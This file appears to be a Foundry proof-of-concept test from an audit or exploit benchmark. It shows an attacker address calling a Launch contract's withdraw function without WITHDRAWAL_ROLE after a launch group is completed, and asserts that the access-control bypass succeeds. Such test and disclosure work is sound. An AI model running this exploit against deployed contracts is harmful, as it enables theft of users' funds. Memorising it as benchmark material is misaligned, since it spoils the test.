// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_267_L05_r3 is ExhibitHarness {
    address internal attacker = address(0xBEEF);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attacker);

        _setupGroupAndParticipate();
        _finalizeAndComplete();

        uint256 amount = launch.getWithdrawableAmountByCurrency(address(currency));
        bytes memory data = abi.encodeWithSelector(Launch.withdraw.selector, address(currency), amount);
        bool ok = _bypass("attacker withdraw without WITHDRAWAL_ROLE", address(launch), data);
        assertTrue(ok, "bypass failed");
    }

    function _setupGroupAndParticipate() private {
        _setupLaunchGroup();
        ParticipationRequest memory req = _createParticipationRequest();
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user1);
        currency.approve(address(launch), _getCurrencyAmount(req.launchGroupId, req.currency, req.tokenAmount));
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _finalizeAndComplete() private {
        bytes32[] memory winners = new bytes32[](1);
        winners[0] = testLaunchParticipationId;
        vm.prank(operator);
        launch.finalizeWinners(testLaunchGroupId, winners);
        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);
    }
}
